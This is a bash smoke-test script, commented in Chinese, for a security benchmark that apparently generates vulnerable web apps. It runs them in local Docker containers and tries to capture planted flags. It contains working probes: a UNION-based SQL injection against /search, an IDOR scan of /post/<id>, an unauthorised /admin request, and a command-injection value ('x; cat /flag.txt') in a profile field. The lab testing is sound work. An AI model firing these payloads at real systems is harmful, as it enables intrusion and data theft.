#!/usr/bin/env bash
# smoke_all.sh — 對 targets/ 下所有生成靶機 build + run，做「大致可利用性」冒煙測試。
#
# ⚠️ 這只是參考篩檢，不是評分。真正的 per-vuln recall 要看 ground truth（人工 exploit
#    + transcript）。這支的用途是：(1) 抓出啟動失敗的站 (2) 快速看每站各類漏洞大致打不打得到。
#
# 關鍵：用 flag 的「前綴」歸類（NMLAB{sqli_...} / idor_ / bac_ / cmdi_），
# 而不是「哪個 vector 先看到任何 flag」——後者會誤標（例如 /search 洩漏私人文章把 idor flag
# 算進 SQLi）。flag 前綴由 flags.env 決定。
#
# 用法：  ./smoke_all.sh            # build 並測 targets/ 下所有含 app.py 的站
#         PORT=8010 ./smoke_all.sh  # 換本機埠
set -uo pipefail   # 不用 -e：單站失敗要繼續
cd "$(dirname "$0")"

PORT="${PORT:-8010}"
RESULT="smoke_results.tsv"
LOGDIR="smoke_logs"
mkdir -p "$LOGDIR"
printf 'id\tboot\tsqli\tidor\tbac\tcmdi\tcaptured\n' > "$RESULT"

cat_flag() { grep -oE "NMLAB\{$1_[^}]*\}" | head -1; }   # 依前綴取某類 flag

# bash 3.2（macOS）沒有 mapfile，用 while-read 填陣列
dirs=()
while IFS= read -r line; do dirs+=("$line"); done < <(find targets -mindepth 1 -maxdepth 1 -type d | sort)
[[ ${#dirs[@]} -eq 0 ]] && { echo "targets/ 下沒有東西，先跑 ./run_generation.sh"; exit 1; }

for d in "${dirs[@]}"; do
  id="$(basename "$d")"
  lid="$(printf '%s' "$id" | tr '[:upper:]' '[:lower:]')"
  [[ -f "$d/app.py" ]] || { echo "skip $id（沒有 app.py）"; continue; }

  echo "== $id =="
  # 1) build（沿用 build_targets.sh 的 flag 注入，保持一致）
  if ! ./build_targets.sh "$d" >"$LOGDIR/$id.build.log" 2>&1; then
    echo "  build 失敗 → 見 $LOGDIR/$id.build.log"
    printf '%s\tBUILD_FAIL\t-\t-\t-\t-\t0\n' "$id" >> "$RESULT"
    continue
  fi

  # 2) run
  cname="smoke_$lid"
  docker rm -f "$cname" >/dev/null 2>&1 || true
  docker run -d --rm --name "$cname" -p "127.0.0.1:$PORT:8000" "vibesec/$lid" >/dev/null 2>&1
  up=""
  for _ in $(seq 1 25); do curl -sf "http://127.0.0.1:$PORT/" >/dev/null 2>&1 && { up=1; break; }; sleep 1; done
  if [[ -z "$up" ]]; then
    echo "  啟動失敗 → log 存 $LOGDIR/$id.run.log"
    docker logs "$cname" >"$LOGDIR/$id.run.log" 2>&1 || true
    docker rm -f "$cname" >/dev/null 2>&1 || true
    printf '%s\tBOOT_FAIL\t-\t-\t-\t-\t0\n' "$id" >> "$RESULT"
    continue
  fi

  B="http://127.0.0.1:$PORT"; J="$(mktemp)"

  # 3a) SQLi：/search UNION，自動試 2~7 欄，用 sqli 前綴確認
  sqli=""
  for c in 2 3 4 5 6 7; do
    cols="$(printf 'value,%.0s' $(seq 1 "$c"))"; cols="${cols%,}"
    v="$(curl -s --get "$B/search" --data-urlencode "q=' UNION SELECT $cols FROM secrets-- " | cat_flag sqli)"
    [[ -n "$v" ]] && { sqli="$v"; break; }
  done

  # 3b) IDOR：/post/<id> 掃私人文章，用 idor 前綴確認
  idor=""
  for i in $(seq 1 20); do
    v="$(curl -s "$B/post/$i" | cat_flag idor)"
    [[ -n "$v" ]] && { idor="$v"; break; }
  done

  # 3c) BAC：註冊一般帳號後打 /admin，用 bac 前綴確認（有做 role 檢查就會是空）
  curl -s -c "$J" -b "$J" "$B/register" -d "username=smoke$$&password=pw" -o /dev/null
  bac="$(curl -s -c "$J" -b "$J" "$B/admin" | cat_flag bac)"

  # 3d) CMDi：/profile url 欄位注 shell，用 cmdi 前綴確認（requests 實作就會是空）
  cmdi="$(curl -s -c "$J" -b "$J" "$B/profile" --data-urlencode "url=x; cat /flag.txt" | cat_flag cmdi)"

  n=0; for v in "$sqli" "$idor" "$bac" "$cmdi"; do [[ -n "$v" ]] && n=$((n+1)); done
  printf '%s\tok\t%s\t%s\t%s\t%s\t%s/4\n' "$id" \
    "${sqli:+Y}" "${idor:+Y}" "${bac:+Y}" "${cmdi:+Y}" "$n" >> "$RESULT"
  echo "  captured=$n/4  (sqli=${sqli:+Y} idor=${idor:+Y} bac=${bac:+Y} cmdi=${cmdi:+Y})"

  docker rm -f "$cname" >/dev/null 2>&1 || true
done

echo
echo "=== 彙總（$RESULT）==="
column -t -s $'\t' "$RESULT"
echo
echo "啟動/建置失敗的站請看 $LOGDIR/。提醒：此表僅供參考，評分以 ground truth 為準。"
